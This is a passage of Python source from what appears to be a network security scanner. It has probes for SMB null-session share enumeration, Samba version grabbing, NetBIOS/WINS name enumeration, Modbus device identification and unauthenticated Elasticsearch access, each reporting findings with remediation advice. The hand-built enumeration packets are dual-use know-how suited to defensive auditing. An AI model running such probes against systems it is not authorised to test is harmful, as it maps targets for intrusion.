      sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      sock.settimeout(self._target_timeout(4))
      sock.connect((target, port))

      def _exchange(cmd, body, tid=0, uid=0, ok_status=(0,)):
        """Send one SMB1 request; return the reply only if it answers `cmd` with an accepted status."""
        payload = self._smb_header(cmd, tid, uid) + body
        sock.sendall(b"\x00" + struct.pack(">I", len(payload))[1:] + payload)
        resp_hdr = self._smb_recv_exact(sock, 4)
        if not resp_hdr:
          return None
        size = struct.unpack(">I", b"\x00" + resp_hdr[1:4])[0]
        if size > 65536:
          return None
        resp = self._smb_recv_exact(sock, size)
        if not resp or len(resp) < 33 or resp[0:4] != b"\xffSMB" or resp[4] != cmd:
          return None
        if struct.unpack_from("<I", resp, 5)[0] not in ok_status:
          return None
        return resp

      def _pipe_call(fid, pdu, tid, uid):
        """Write one DCE/RPC PDU to the pipe, read one back; return the PDU bytes or None."""
        # Write AndX, wc 14: AndX(4) FID Offset Timeout WriteMode Remaining DataLenHigh DataLen DataOffset OffsetHigh
        wr = struct.pack("<BBBHH", 14, 0xFF, 0, 0, fid) + struct.pack("<II", 0, 0)
        wr += struct.pack("<HHHHH", 0x0008, 0, 0, len(pdu), 32 + 1 + 28 + 2) + struct.pack("<I", 0)
        if not _exchange(0x2F, wr + struct.pack("<H", len(pdu)) + pdu, tid, uid):
          return None
        # Read AndX, wc 12: AndX(4) FID Offset MaxCount MinCount Timeout Remaining OffsetHigh. A pipe read
        # has no minimum: a MinCount above the bytes waiting blocks.
        rd = struct.pack("<BBBHH", 12, 0xFF, 0, 0, fid) + struct.pack("<IHHIH", 0, 4280, 0, 0, 0)
        rd += struct.pack("<I", 0) + struct.pack("<H", 0)
        resp = _exchange(0x2E, rd, tid, uid)  # status 0x80000005 (more data) is refused: incomplete
        # wc 12; DataLength is word 5 and DataOffset word 6 (MS-CIFS 2.2.4.42.2)
        if not resp or len(resp) < 59 or resp[32] != 12:
          return None
        data_len, data_off = struct.unpack_from("<HH", resp, 33 + 5 * 2)
        if data_off < 59 or data_off + data_len > len(resp):
          return None
        return resp[data_off:data_off + data_len]

      def _dce_body(pdu, ptype, header_size):
        """The bytes after `header_size` of a single-fragment PDU of `ptype`, else None (nak/fault/short)."""
        if not pdu or len(pdu) < header_size or pdu[0] != 5 or pdu[2] != ptype or pdu[3] & 3 != 3:
          return None
        frag_len = struct.unpack_from("<H", pdu, 8)[0]
        if frag_len < header_size or frag_len > len(pdu):
          return None
        return pdu[header_size:frag_len]

      # ---- 1. Negotiate (NT LM 0.12) ----
      dialects = b"\x02NT LM 0.12\x00"
      if not _exchange(0x72, struct.pack("<BH", 0, len(dialects)) + dialects):
        return []

      # ---- 2. Session Setup AndX (null creds) ----
      # Accept STATUS_SUCCESS (0) or STATUS_MORE_PROCESSING_REQUIRED (0xC0000016)
      sess_resp = _exchange(0x73, self._smb_null_session_request(), ok_status=(0, 0xC0000016))
      if not sess_resp:
        return []
      uid = struct.unpack_from("<H", sess_resp, 28)[0]

      # ---- 3. Tree Connect AndX to \\target\IPC$ ----
      path_str = f"\\\\{target}\\IPC$".encode("utf-16-le") + b"\x00\x00"
      tc_password = b"\x00"
      tc_byte_data = tc_password + path_str + b"?????\x00"
      tc_words = struct.pack("<BBBHHH",
        4,         # word count
        0xFF,      # AndXCommand: no further
        0,         # reserved
        0,         # AndXOffset
        0,         # flags
        len(tc_password),  # password length
      )
      tc_resp = _exchange(0x75, tc_words + struct.pack("<H", len(tc_byte_data)) + tc_byte_data, uid=uid)
      if not tc_resp:
        return []
      tid = struct.unpack_from("<H", tc_resp, 24)[0]

      # ---- 4. NT Create AndX -- open \srvsvc named pipe ----
      pipe_name = "\\srvsvc".encode("utf-16-le") + b"\x00\x00"
      # NT Create AndX words: word_count=24
      nc_words = struct.pack("<BB", 24, 0xFF)  # word count, AndXCommand
      nc_words += struct.pack("<B", 0)          # reserved
      nc_words += struct.pack("<H", 0)          # AndXOffset
      nc_words += struct.pack("<B", 0)          # reserved2
      nc_words += struct.pack("<H", len(pipe_name))  # name length
      nc_words += struct.pack("<I", 0x00000016)  # create flags
      nc_words += struct.pack("<I", 0)           # root FID
      nc_words += struct.pack("<I", 0x0002019F)  # desired access (read/write/execute)
      nc_words += struct.pack("<Q", 0)           # allocation size
      nc_words += struct.pack("<I", 0)           # ext file attributes
      nc_words += struct.pack("<I", 0x00000007)  # share access (read|write|delete)
      nc_words += struct.pack("<I", 0x00000001)  # create disposition (open)
      nc_words += struct.pack("<I", 0x00000000)  # create options
      nc_words += struct.pack("<I", 0x00000002)  # impersonation level
      nc_words += struct.pack("<B", 0)           # security flags

      # header 32 + wc 1 + 48 + byte count 2 is odd: a 1-byte pad aligns the Unicode name (MS-CIFS 2.2.4.64.1)
      nc_bytes = b"\x00" + pipe_name
      nc_resp = _exchange(0xA2, nc_words + struct.pack("<H", len(nc_bytes)) + nc_bytes, tid, uid)
      # FID: header(32) + wc(1) + AndXCommand(1) + reserved(1) + AndXOffset(2) + OpLockLevel(1) = offset 38
      if not nc_resp or len(nc_resp) < 40 or nc_resp[32] < 1:
        return []
      fid = struct.unpack_from("<H", nc_resp, 38)[0]

      # ---- 5. DCE/RPC Bind to srvsvc ----
      # srvsvc UUID: 4b324fc8-1670-01d3-1278-5a47bf6ee188 v3.0
      # NDR transfer syntax: 8a885d04-1ceb-11c9-9fe8-08002b104860 v2.0
      srvsvc_uuid = (
        struct.pack("<IHH", 0x4B324FC8, 0x1670, 0x01D3)
        + b"\x12\x78\x5A\x47\xBF\x6E\xE1\x88"
      )
      ndr_uuid = (
        struct.pack("<IHH", 0x8A885D04, 0x1CEB, 0x11C9)
        + b"\x9F\xE8\x08\x00\x2B\x10\x48\x60"
      )

      # Context item: abstract syntax + transfer syntax
      ctx_item = struct.pack("<HBB", 0, 1, 0)  # context_id=0, num_transfer=1, reserved
      ctx_item += srvsvc_uuid + struct.pack("<HH", 3, 0)  # version 3.0
      ctx_item += ndr_uuid + struct.pack("<HH", 2, 0)     # version 2.0

      bind_body = struct.pack("<HHI", 4280, 4280, 0)  # max xmit, max recv, assoc group
      bind_body += struct.pack("<I", 1)  # num_ctx_items (with padding byte included)
      bind_body += ctx_item

      # DCE/RPC header (16 bytes): version=5, minor=0, type=11(bind), flags=3
      dce_hdr = struct.pack("<BBBBIHHI",
        5, 0,        # version major, minor
        11,          # packet type: bind
        3,           # flags: first_frag | last_frag
        0x00000010,  # data representation (little-endian, ASCII, IEEE)
        16 + len(bind_body),  # frag length
        0,           # auth length
        1,           # call id
      )
      ack = _dce_body(_pipe_call(fid, dce_hdr + bind_body, tid, uid), 12, 16)  # 12 = bind_ack, 13 = bind_nak
      if ack is None or len(ack) < 12:
        return []
      # bind_ack: max_xmit, max_recv, assoc group, secondary address (counted, padded to 4), then the results
      res_off = (8 + 2 + struct.unpack_from("<H", ack, 8)[0] + 3) & ~3
      if len(ack) < res_off + 6 or ack[res_off] < 1 or struct.unpack_from("<H", ack, res_off + 4)[0] != 0:
        return []  # no accepted presentation context

      # ---- 6. NetShareEnumAll request (opnum 15) ----
      # Stub data: server name as referent pointer + info level + enum handle
      server_name_u16 = target.encode("utf-16-le") + b"\x00\x00"
      # Pad to 4-byte boundary
      name_padded = server_name_u16
      if len(name_padded) % 4:
        name_padded += b"\x00" * (4 - len(name_padded) % 4)

      char_count = len(server_name_u16) // 2  # number of UTF-16 chars including null

      stub = struct.pack("<I", 0x00020000)        # referent ID (pointer)
      stub += struct.pack("<I", char_count)        # max count
      stub += struct.pack("<I", 0)                 # offset
      stub += struct.pack("<I", char_count)        # actual count
      stub += name_padded                          # server name (UTF-16LE, padded)
      stub += struct.pack("<I", 1)                 # info level = 1
      stub += struct.pack("<I", 1)                 # switch value = 1
      stub += struct.pack("<I", 0x00020004)        # info struct pointer (referent)
      stub += struct.pack("<I", 0)                 # entries read = 0
      stub += struct.pack("<I", 0)                 # null buffer pointer
      stub += struct.pack("<I", 0xFFFFFFFF)        # preferred max length
      stub += struct.pack("<I", 0x00020008)        # resume handle pointer (non-null referent)
      stub += struct.pack("<I", 0)                 # resume handle value

      dce_req_hdr = struct.pack("<BBBBIHHI",
        5, 0,        # version
        0,           # packet type: request
        3,           # flags: first_frag | last_frag
        0x00000010,  # data representation
        16 + 8 + len(stub),  # frag length (16 header + 8 request fields + stub)
        0,           # auth length
        2,           # call id
      )
      # Request PDU fields: alloc_hint, context_id, opnum
      dce_req_body = struct.pack("<IHH", len(stub), 0, 15)  # opnum 15 = NetShareEnumAll
      # response PDU: 16 header + alloc_hint(4) + context_id(2) + cancel_count(1) + reserved(1), then the stub
      resp_stub = _dce_body(_pipe_call(fid, dce_req_hdr + dce_req_body + stub, tid, uid), 2, 24)
      if resp_stub is None:
        return []
      return self._parse_netshareenumall_response(resp_stub)

    except Exception:
      return []
    finally:
      if sock:
        try:
          sock.close()
        except Exception:
          pass

  @staticmethod
  def _smb_clean_text(text):
    """Target-supplied share text: C0/C1 and bidi control characters dropped, at most 256 characters."""
    bad = set(range(0x20)) | set(range(0x7F, 0xA0)) | {0x200E, 0x200F} | set(range(0x202A, 0x202F)) | set(range(0x2066, 0x206A))
    return "".join(c for c in text if ord(c) not in bad)[:256]

  @staticmethod
  def _parse_netshareenumall_response(stub):
    """Parse a NetShareEnumAll (level 1) DCE/RPC stub response into a share list.

    Any inconsistency (null name pointer, count mismatch, string not within the buffer or without its
    terminator, a missing or non-zero trailing WERROR) rejects the whole reply: ``[]``.

    Parameters
    ----------
    stub : bytes
      DCE/RPC stub data (after the 24-byte response header).

    Returns
    -------
    list[dict]
      Each dict: {"name": str, "type": int, "comment": str}.
    """
    try:
      # info_level, switch_value, container referent, entries_read, array referent, array max_count
      level, switch, container_ref, entries, array_ref, max_count = struct.unpack_from("<6I", stub, 0)
      if level != 1 or switch != 1 or not container_ref or not array_ref:
        return []
      if not 0 < entries <= 500 or max_count < entries:
        return []
      offset = 24
      records = []
      for _ in range(entries):
        name_ptr, share_type, comment_ptr = struct.unpack_from("<3I", stub, offset)
        if not name_ptr:
          return []
        records.append((share_type, bool(comment_ptr)))
        offset += 12

      def read_ndr_string(off):
        """An NDR conformant+varying Unicode string, ``(text, next offset)``; ValueError when malformed."""
        max_chars, str_offset, actual = struct.unpack_from("<3I", stub, off)
        off += 12
        if str_offset != 0 or not 1 <= actual <= max_chars or off + actual * 2 > len(stub):
          raise ValueError("bad NDR string header")
        raw = stub[off:off + actual * 2]
        if raw[-2:] != b"\x00\x00":
          raise ValueError("NDR string not terminated")
        off += actual * 2
        return raw[:-2].decode("utf-16-le"), off + (-off % 4)  # strings start on a 4-byte boundary

      shares = []
      for share_type, has_comment in records:  # deferred strings: name then comment, per entry
        name, offset = read_ndr_string(offset)
        comment = ""
        if has_comment:
          comment, offset = read_ndr_string(offset)
        name = _ServiceInfraMixin._smb_clean_text(name)
        if not name:
          return []
        shares.append({"name": name, "type": share_type, "comment": _ServiceInfraMixin._smb_clean_text(comment)})

      # TotalEntries (never below the entries read), the resume handle (null, or referent + value), then WERROR
      if struct.unpack_from("<I", stub, offset)[0] < entries:
        return []
      offset += 4
      offset += 8 if struct.unpack_from("<I", stub, offset)[0] else 4
      if struct.unpack_from("<I", stub, offset)[0] != 0:
        return []
      return shares
    except Exception:
      return []

  def _smb_try_null_session(self, target, port):
    """Attempt SMBv1 null session to extract Samba version from SessionSetup response.

    Returns
    -------
    str or None
      Extracted Samba version string (e.g. '4.6.3'), or None.
    """
    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      sock.settimeout(self._target_timeout(3))
      sock.connect((target, port))

      # --- Negotiate ---
      dialects = b"\x02NT LM 0.12\x00"
      smb_header = bytearray(32)
      smb_header[0:4] = b"\xffSMB"
      smb_header[4] = 0x72  # Negotiate
      smb_header[13] = 0x18
      struct.pack_into("<H", smb_header, 14, 0xC803)
      smb_body = struct.pack("<BH", 0, len(dialects)) + dialects
      payload = bytes(smb_header) + smb_body
      nb_hdr = b"\x00" + struct.pack(">I", len(payload))[1:]
      sock.sendall(nb_hdr + payload)

      # Read negotiate response
      resp_hdr = self._smb_recv_exact(sock, 4)
      if not resp_hdr:
        sock.close()
        return None
      resp_len = struct.unpack(">I", b"\x00" + resp_hdr[1:4])[0]
      self._smb_recv_exact(sock, min(resp_len, 4096))

      # --- Session Setup AndX (null session) ---
      smb_header2 = bytearray(32)
      smb_header2[0:4] = b"\xffSMB"
      smb_header2[4] = 0x73  # Session Setup AndX
      smb_header2[13] = 0x18
      struct.pack_into("<H", smb_header2, 14, 0xC803)

      # Word count = 13 (standard Session Setup AndX)
      words = struct.pack("<BBHHIHIHII",
        13,        # word count
        0xFF,      # AndXCommand: no further commands
        0,         # reserved
        0,         # AndXOffset
        65535,     # max buffer size
        1,         # max mpx count
        0,         # VC number
        0,         # session key (low)
        0,         # ANSI password length
        0,         # Unicode password length
      )
      # Capabilities
      words += struct.pack("<I", 0x000000D4)

      # Byte data: empty passwords + NativeOS + NativeLanManager
      byte_data = b"\x00"  # null padding for alignment
      byte_count = struct.pack("<H", len(byte_data))
      payload2 = bytes(smb_header2) + words + byte_count + byte_data

      nb_hdr2 = b"\x00" + struct.pack(">I", len(payload2))[1:]
      sock.sendall(nb_hdr2 + payload2)

      # Read session setup response
      resp_hdr2 = self._smb_recv_exact(sock, 4)
      if not resp_hdr2:
        sock.close()
        return None
      resp_len2 = struct.unpack(">I", b"\x00" + resp_hdr2[1:4])[0]
      resp_data2 = self._smb_recv_exact(sock, min(resp_len2, 4096))
      sock.close()

      if not resp_data2:
        return None

      # Extract NativeOS string — contains "Samba x.y.z" or "Windows ..."
      # Search the response bytes for "Samba" followed by a version
      resp_text = resp_data2.decode("utf-8", errors="ignore")
      samba_match = _re.search(r'Samba\s+(\d+\.\d+(?:\.\d+)?)', resp_text)
      if samba_match:
        return samba_match.group(1)

      # Also try UTF-16-LE decoding
      resp_text_u16 = resp_data2.decode("utf-16-le", errors="ignore")
      samba_match_u16 = _re.search(r'Samba\s+(\d+\.\d+(?:\.\d+)?)', resp_text_u16)
      if samba_match_u16:
        return samba_match_u16.group(1)

    except Exception:
      pass
    return None


  # NetBIOS name suffix → human-readable type
  _NBNS_SUFFIX_TYPES = {
    0x00: "Workstation",
    0x03: "Messenger (logged-in user)",
    0x20: "File Server (SMB sharing)",
    0x1C: "Domain Controller",
    0x1B: "Domain Master Browser",
    0x1E: "Browser Election Service",
  }

  @register_probe(
    display_name="WINS / NetBIOS service detection",
    description=(
      "WINS (TCP/42) and NetBIOS Name Service (UDP/137) probes. "
      "Detects legacy Windows name resolution exposure."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(200,),
    default_owasp=("A05:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
  )
  def _service_info_wins(self, target, port):  # ports: 42 (WINS/TCP), 137 (NBNS/UDP)
    """
    Probe WINS / NetBIOS Name Service for name enumeration and service detection.

    Port 42 (TCP): WINS replication — sends MS-WINSRA Association Start Request
    to fingerprint the service and extract NBNS version.  Also fires a UDP
    side-probe to port 137 for NetBIOS name enumeration.
    Port 137 (UDP): NBNS — sends wildcard node-status query (RFC 1002) to
    enumerate registered NetBIOS names.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    findings = []
    raw = {"banner": None, "netbios_names": [], "wins_responded": False}

    # -- Build NetBIOS wildcard node-status query (RFC 1002) --
    tid = struct.pack('>H', random.randint(0, 0xFFFF))
    #   Flags: 0x0010 (recursion desired)
    #   Questions: 1, Answers/Auth/Additional: 0
    header = tid + struct.pack('>HHHHH', 0x0010, 1, 0, 0, 0)
    #   Encoded wildcard name "*" (first-level NetBIOS encoding)
    #   '*' (0x2A) → half-bytes 0x02, 0x0A → chars 'C','K', padded with 'A' (0x00 half-bytes)
    qname = b'\x20' + b'CKAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' + b'\x00'
    #   Type: NBSTAT (0x0021), Class: IN (0x0001)
    question = struct.pack('>HH', 0x0021, 0x0001)
    nbns_query = header + qname + question

    def _parse_nbns_response(data):
      """Parse a NetBIOS node-status response and return list of (name, suffix, flags)."""
      names = []
      if len(data) < 14:
        return names
      # Verify transaction ID matches
      if data[:2] != tid:
        return names
      ancount = struct.unpack('>H', data[6:8])[0]
      if ancount == 0:
        return names
      # Skip past header (12 bytes) then answer name (compressed pointer or full)
      idx = 12
      if idx < len(data) and data[idx] & 0xC0 == 0xC0:
        idx += 2
      else:
        while idx < len(data) and data[idx] != 0:
          idx += data[idx] + 1
        idx += 1
      # Type (2) + Class (2) + TTL (4) + RDLength (2) = 10 bytes
      if idx + 10 > len(data):
        return names
      idx += 10
      if idx >= len(data):
        return names
      num_names = data[idx]
      idx += 1
      # Each name entry: 15 bytes name + 1 byte suffix + 2 bytes flags = 18 bytes
      for _ in range(num_names):
        if idx + 18 > len(data):
          break
        name_bytes = data[idx:idx + 15]
        suffix = data[idx + 15]
        flags = struct.unpack('>H', data[idx + 16:idx + 18])[0]
        name = name_bytes.decode('ascii', errors='ignore').rstrip()
        names.append((name, suffix, flags))
        idx += 18
      return names

    def _udp_nbns_probe(udp_port):
      """Send UDP NBNS wildcard query, return parsed names or empty list."""
      sock = None
      try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(self._target_timeout(3))
        sock.sendto(nbns_query, (target, udp_port))
        data, _ = sock.recvfrom(1024)
        return _parse_nbns_response(data)
      except Exception:
        return []
      finally:
        if sock is not None:
          sock.close()

    def _add_nbns_findings(names, probe_label):
      """Populate raw data and findings from enumerated NetBIOS names."""
      raw["netbios_names"] = [
        {"name": n, "suffix": f"0x{s:02X}", "type": self._NBNS_SUFFIX_TYPES.get(s, f"Unknown(0x{s:02X})")}
        for n, s, _f in names
      ]
      name_list = "; ".join(
        f"{n} <{s:02X}> ({self._NBNS_SUFFIX_TYPES.get(s, 'unknown')})"
        for n, s, _f in names
      )
      findings.append(Finding(
        severity=Severity.MEDIUM,
        cvss_vector=V.INFO_DISCLOSURE_MEDIUM,
        title="NetBIOS name enumeration successful",
        description=(
          f"{probe_label} responded to a wildcard node-status query, "
          "leaking computer name, domain membership, and potentially logged-in users."
        ),
        evidence=f"Names: {name_list[:200]}",
        remediation="Block UDP port 137 at the firewall; disable NetBIOS over TCP/IP in network adapter settings.",
        owasp_id="A01:2021",
        cwe_id="CWE-200",
        confidence="certain",
      ))
      findings.append(Finding(
        severity=Severity.INFO,
        title="NetBIOS names discovered",
        description=f"Enumerated {len(names)} names: {name_list}",
        evidence=f"Names: {name_list[:300]}",
        confidence="certain",
      ))

    try:
      if port == 137:
        # -- Direct UDP NBNS probe --
        names = _udp_nbns_probe(137)
        if names:
          raw["banner"] = f"NBNS: {len(names)} name(s) enumerated"
          _add_nbns_findings(names, f"NBNS on {target}:{port}")
        else:
          raw["banner"] = "NBNS port open (no response to wildcard query)"
          findings.append(Finding(
            severity=Severity.INFO,
            title="NBNS port open but no names returned",
            description=f"UDP port {port} on {target} did not respond to NetBIOS wildcard query.",
            confidence="tentative",
          ))
      else:
        # -- TCP WINS replication probe (MS-WINSRA Association Start Request) --
        # Also attempt UDP NBNS side-probe to port 137 for name enumeration
        names = _udp_nbns_probe(137)
        if names:
          _add_nbns_findings(names, f"NBNS side-probe to {target}:137")

        # Build MS-WINSRA Association Start Request per [MS-WINSRA] §2.2.3:
        #   Common Header (16 bytes):
        #     Packet Length:               41 (0x00000029) — excludes this field
        #     Reserved:                    0x00007800 (opcode, ignored by spec)
        #     Destination Assoc Handle:    0x00000000 (first message, unknown)
        #     Message Type:                0x00000000 (Association Start Request)
        #   Body (25 bytes):
        #     Sender Assoc Handle:         random 4 bytes
        #     NBNS Major Version:          2 (required)
        #     NBNS Minor Version:          5 (Win2k+)
        #     Reserved:                    21 zero bytes (pad to 41)
        sender_ctx = random.randint(1, 0xFFFFFFFF)
        wrepl_header = struct.pack('>I', 41)           # Packet Length
        wrepl_header += struct.pack('>I', 0x00007800)  # Reserved / opcode
        wrepl_header += struct.pack('>I', 0)           # Destination Assoc Handle
        wrepl_header += struct.pack('>I', 0)           # Message Type: Start Request
        wrepl_body = struct.pack('>I', sender_ctx)     # Sender Assoc Handle
        wrepl_body += struct.pack('>HH', 2, 5)         # Major=2, Minor=5
        wrepl_body += b'\x00' * 21                     # Reserved padding
        wrepl_packet = wrepl_header + wrepl_body

        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(self._target_timeout(3))
        sock.connect((target, port))
        sock.sendall(wrepl_packet)

        # Distinguish three recv outcomes:
        #   data received  → parse as WREPL (confirmed WINS)
        #   timeout        → connection held open, no reply (likely WINS, non-partner)
        #   empty / closed → server sent FIN immediately (unconfirmed service)
        data = None
        recv_timed_out = False
        try:
          data = sock.recv(1024)
        except socket.timeout:
          recv_timed_out = True
        finally:
          sock.close()

        if data and len(data) >= 20:
          raw["wins_responded"] = True
          # Parse response: first 4 bytes = Packet Length, next 16 = common header
          resp_msg_type = struct.unpack('>I', data[12:16])[0] if len(data) >= 16 else None
          version_info = ""
          if resp_msg_type == 1 and len(data) >= 24:
            # Association Start Response — extract version
            resp_major = struct.unpack('>H', data[20:22])[0] if len(data) >= 22 else None
            resp_minor = struct.unpack('>H', data[22:24])[0] if len(data) >= 24 else None
            if resp_major is not None:
              version_info = f" (NBNS version {resp_major}.{resp_minor})"
              raw["nbns_version"] = {"major": resp_major, "minor": resp_minor}
          raw["banner"] = f"WINS replication service{version_info}"
          findings.append(Finding(
            severity=Severity.MEDIUM,
            title="WINS replication service exposed",
            description=(
              f"WINS on {target}:{port} responded to a WREPL Association Start Request{version_info}. "
              "WINS is a legacy name-resolution service vulnerable to spoofing, enumeration, and "
              "multiple remote code execution flaws (CVE-2004-1080, CVE-2009-1923, CVE-2009-1924). "
              "It should not be accessible from untrusted networks."
            ),
            evidence="The response matches the WINS replication protocol (MS-WINSRA).",
            remediation=(
              "Decommission WINS or restrict TCP port 42 to trusted replication partners. "
              "If WINS is required, apply all patches (MS04-045, MS09-039) and set the registry key "
              "RplOnlyWCnfPnrs=1 to accept replication only from configured partners."
            ),
            owasp_id="A01:2021",
            cwe_id="CWE-284",
            confidence="certain",
          ))
        elif data:
          # Got some data but not enough for a valid WREPL response
          raw["wins_responded"] = True
          raw["banner"] = f"Port {port} responded ({len(data)} bytes, non-WREPL)"
          findings.append(Finding(
            severity=Severity.LOW,
            cvss_vector=V.INFO_DISCLOSURE_LOW,
            title=f"Service on port {port} responded but is not standard WINS",
            description=(
              f"TCP port {port} on {target} returned data that does not match the "
              "WINS replication protocol (MS-WINSRA). Another service may be listening."
            ),
            evidence="The response does not match the WINS replication protocol.",
            confidence="tentative",
          ))
        elif recv_timed_out:
          # Connection accepted AND held open after our WREPL packet, but no
          # reply — consistent with WINS silently dropping a non-partner request
          # (RplOnlyWCnfPnrs=1).  A non-WINS service would typically RST or FIN.
          raw["banner"] = "WINS likely (connection held, no WREPL reply)"
          findings.append(Finding(
            severity=Severity.MEDIUM,
            title="WINS replication port open (non-partner rejected)",
            description=(
              f"TCP port {port} on {target} accepted a WREPL Association Start Request "
              "and held the connection open without responding, consistent with a WINS "
              "server configured to reject non-partner replication (RplOnlyWCnfPnrs=1). "
              "An exposed WINS port is a legacy attack surface subject to remote code "
              "execution flaws (CVE-2004-1080, CVE-2009-1923, CVE-2009-1924)."
            ),
            evidence="TCP connection accepted and held open; WREPL handshake: no reply after 3 s",
            remediation=(
              "Block TCP port 42 at the firewall if WINS replication is not needed. "
              "If required, restrict to trusted replication partners only."
            ),
            owasp_id="A01:2021",
            cwe_id="CWE-284",
            confidence="firm",
          ))
        else:
          # recv returned empty — server immediately closed the connection.
          # Cannot confirm WINS; don't produce a finding. The port scan
          # already reports the open port; a "service unconfirmed" finding
          # adds no actionable value to the report.
          pass
    except Exception as e:
      return probe_error(target, port, "WINS/NBNS", e)

    if not findings:
      # Could not confirm WINS — downgrade the protocol label so the UI
      # does not display an unverified "WINS" tag from WELL_KNOWN_PORTS.
      port_protocols = self.state.get("port_protocols")
      if port_protocols and port_protocols.get(port) in ("wins", "nbns"):
        port_protocols[port] = "unknown"
      return None

    return probe_result(raw_data=raw, findings=findings)

  @staticmethod
  def _is_modbus_reply(data, function_code):
    """True for a valid Modbus/TCP reply (or exception reply) to ``function_code``."""
    return (len(data) >= 8 and data[2:4] == b'\x00\x00'
            and data[7] in (function_code, function_code | 0x80))

  @register_probe(
    display_name="Modbus service detection",
    description=(
      "Modbus/TCP read-only function 0x2B / MEI 0x0E (Read Device Identification) "
      "probe. Detects ICS/SCADA exposure on the public internet."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(287, 200),
    default_owasp=("A07:2021",),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
  )
  def _service_info_modbus(self, target, port):  # default port: 502
    """
    Send Modbus device identification request to detect exposed PLCs.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    findings = []
    raw = {"banner": None}
    try:
      sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
      sock.settimeout(self._target_timeout(3))
      sock.connect((target, port))
      request = b'\x00\x01\x00\x00\x00\x05\x01\x2b\x0e\x01\x00'  # MBAP length 5: unit + 4 PDU bytes
      sock.sendall(request)
      data = sock.recv(256)
      if data:
        readable = ''.join(chr(b) if 32 <= b < 127 else '.' for b in data)
        raw["banner"] = readable.strip()[:120]
      if data and not self._is_modbus_reply(data, 0x2b):
        findings.append(Finding(
          severity=Severity.INFO,
          title="Port answered, not Modbus-confirmed",
          description=f"{target}:{port} replied to a Modbus request, but the reply is not a valid Modbus/TCP frame.",
          evidence="Reply failed Modbus validation (length, protocol id or function code).",
          remediation="Verify the service on this port manually.",
          confidence="tentative",
        ))
      elif data:
        findings.append(Finding(
          severity=Severity.CRITICAL,
          title="Modbus device responded to identification request",
          description=f"Industrial control system on {target}:{port} is accessible without authentication. "
                      "Modbus has no built-in security — any network access means full device control.",
          evidence="The device answered a Modbus Device Identification request.",
          remediation="Isolate Modbus devices on a dedicated OT network; deploy a Modbus-aware firewall.",
          owasp_id="A01:2021",
          cwe_id="CWE-284",
          confidence="certain",
        ))
      sock.close()
    except Exception as e:
      return probe_error(target, port, "Modbus", e)
    return probe_result(raw_data=raw, findings=findings)


  @register_probe(
    display_name="Elasticsearch service detection",
    description=(
      "GET / + cluster info probe. Detects unauthenticated ES, "
      "version, JVM info, and public-IP classification (data leak)."
    ),
    category=CATEGORY_SERVICE_INFO,
    default_cwe=(287, 200),
    default_owasp=("A05:2021", "A07:2021"),
    cvss_template="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
  )
  def _service_info_elasticsearch(self, target, port):  # default port: 9200
    """
    Deep Elasticsearch probe: cluster info, index listing, node IPs, CVE matching.

    Parameters
    ----------
    target : str
      Hostname or IP address.
    port : int
      Port being probed.

    Returns
    -------
    dict
      Structured findings.
    """
    findings, raw = [], {"cluster_name": None, "version": None}
    base_url = f"http://{target}" if port == 80 else f"http://{target}:{port}"

    # First check if this is actually Elasticsearch (GET / must return JSON with cluster_name or tagline)
    findings += self._es_check_root(base_url, raw)
    if not raw["cluster_name"] and not raw.get("tagline"):
      # Not Elasticsearch — skip further probing to avoid noise on regular HTTP ports
      return None

    findings += self._es_check_indices(base_url, raw)
    findings += self._es_check_nodes(base_url, raw)

    if raw["version"]:
      findings += check_cves("elasticsearch", raw["version"])

    if not findings:
      findings.append(Finding(Severity.INFO, "Elasticsearch probe clean", "No issues detected."))

    return probe_result(raw_data=raw, findings=findings)

  def _es_check_root(self, base_url, raw):
    """GET / — extract version, cluster name."""
    findings = []
    try:
      resp = requests.get(base_url, timeout=self._target_timeout(3))
      if resp.ok:
        try:
          data = resp.json()
          raw["cluster_name"] = data.get("cluster_name")
          ver_info = data.get("version", {})
          raw["version"] = ver_info.get("number") if isinstance(ver_info, dict) else None
          raw["tagline"] = data.get("tagline")
          findings.append(Finding(
            severity=Severity.HIGH,
            cvss_vector=V.SENSITIVE_DATA_EXPOSED,
            title=f"Elasticsearch cluster metadata exposed",
            description=f"Cluster '{raw['cluster_name']}' version {raw['version']} accessible without auth.",
            evidence=f"cluster={raw['cluster_name']}, version={raw['version']}",
            remediation="Enable X-Pack security or restrict network access.",
            owasp_id="A01:2021",
            cwe_id="CWE-284",
            confidence="certain",
          ))
        except Exception:
          if 'cluster_name' in resp.text:
            findings.append(Finding(
              severity=Severity.HIGH,
              cvss_vector=V.SENSITIVE_DATA_EXPOSED,
              title="Elasticsearch cluster metadata exposed",
              description=f"Cluster metadata accessible at {base_url}.",
              evidence=resp.text[:200],
              remediation="Enable authentication.",
              owasp_id="A01:2021",
              cwe_id="CWE-284",
              confidence="firm",
            ))
    except Exception:
      pass
    return findings

  def _es_check_indices(self, base_url, raw):
    """GET /_cat/indices — list accessible indices."""
    findings = []
    try:
      resp = requests.get(f"{base_url}/_cat/indices?v", timeout=self._target_timeout(3))
      if resp.ok and resp.text.strip():
        lines = resp.text.strip().split("\n")
        index_count = max(0, len(lines) - 1)  # subtract header
        raw["index_count"] = index_count
        if index_count > 0:
          findings.append(Finding(
            severity=Severity.HIGH,
            cvss_vector=V.SENSITIVE_DATA_EXPOSED,
            title="Elasticsearch indices accessible without authentication",
            description=f"{index_count} indices listed without authentication.",
            evidence="\n".join(lines[:6]),
            remediation="Enable authentication and restrict index access.",
            owasp_id="A01:2021",
            cwe_id="CWE-284",
            confidence="certain",
          ))
    except Exception:
      pass
